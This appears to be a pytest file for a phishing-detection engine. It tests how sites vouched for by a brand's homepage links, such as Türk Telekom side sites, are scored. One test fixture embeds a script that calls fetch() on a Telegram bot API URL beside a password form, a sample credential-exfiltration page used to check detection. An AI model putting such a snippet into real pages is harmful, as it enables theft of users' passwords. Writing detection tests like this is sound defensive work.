"""A brand vouches for its side sites by linking to them (modules/engine/brand_links.py)."""
import pytest

from modules.dataset import self_learning
from modules.dataset.store import Sample
from modules.engine import brand_links, score, url_model
from modules.engine.page_signals import Page
from modules.engine.signals import Signal

HOME = 'https://www.turktelekom.com.tr/'
SIDE = 'https://turktelekomdeneme.com.tr/'
PAGE = '<html><title>Türk Telekom Deneme</title><h1>Türk Telekom Deneme</h1><p>Haberler</p></html>'


def home(*links, url=HOME, label=0):
    body = ''.join(f'<a href="{link}">x</a>' for link in links)
    return Sample(url=url, label=label, source='login', captured_at='2026-12-09T00:00:00+00:00', status=200, html=f'<html>{body}</html>', final_url=url)


def codes(url, html=PAGE):
    _, signals, *_ = score.collect_url(url, fetch=lambda u: Page(u, 200, html), rdap=lambda d: None)
    return {s.code for s in signals}


def test_a_side_site_the_brand_links_to_is_no_imitation():
    assert {'brand_in_host', 'brand_on_page'} <= codes(SIDE)
    brand_links.save(self_learning.brand_links([home(SIDE)]))
    assert not {'brand_in_host', 'brand_on_page'} & codes(SIDE)


def test_a_vouched_site_is_not_trusted_and_only_for_that_brand():
    brand_links.save({'Türk Telekom': {'turktelekomdeneme.com.tr'}})
    stolen = '<script>fetch("https://api.telegram.org/bot123456789:AAE/x")</script><form><input type="password"></form>'
    assert 'telegram_exfil' in codes(SIDE, PAGE + stolen)
    assert 'brand_on_page' in codes(SIDE, '<html><title>Netflix</title><p>x</p></html>')


@pytest.mark.parametrize('link', ['https://turktelekom.azurefd.net/', 'https://turktelekom.vercel.app/', 'https://bit.ly/abc', 'tel:+904441444', '/kampanya',
                                  'https://www.google.com/'])
def test_places_where_anyone_can_open_a_page_are_never_vouched(link):
    assert not any(self_learning.brand_links([home(link)]).values())


def test_only_the_brands_own_honest_pages_vouch_and_suppliers_do_not_count():
    assert self_learning.brand_links([home(SIDE, url='https://turktelekom-giris.top/')]) == {}
    assert self_learning.brand_links([home(SIDE, label=1)]) == {}
    shared = self_learning.brand_links([home('https://olcum-firmasi.com/'), home('https://olcum-firmasi.com/', url='https://www.turkcell.com.tr/')])
    assert not any(shared.values())


def test_garanti_bbva_is_not_read_as_a_foreign_bank_on_its_own_side_site():
    html = '<html><title>Garanti BBVA Emekli Sandığı</title><h1>Garanti BBVA Emekli Sandığı</h1></html>'
    assert 'brand_on_page' not in codes('https://garantiemeklisandigi.org.tr/', html)


def test_a_phishing_like_address_is_not_cleared_by_where_it_forwards(monkeypatch):
    monkeypatch.setattr(score, 'address_signals', lambda t: [Signal('url_model', 11, 'x')] if 'kotu' in t.host else [])
    assert url_model.load() is None
    _, signals, *_ = score.collect_url('https://kotu-adres.com/', fetch=lambda u: Page('https://play.google.com/store/apps/details?id=x', 200, '<p>x</p>'),
                                       rdap=lambda d: None)
    assert 'trusted_domain' not in {s.code for s in signals} and 'url_model' in {s.code for s in signals}
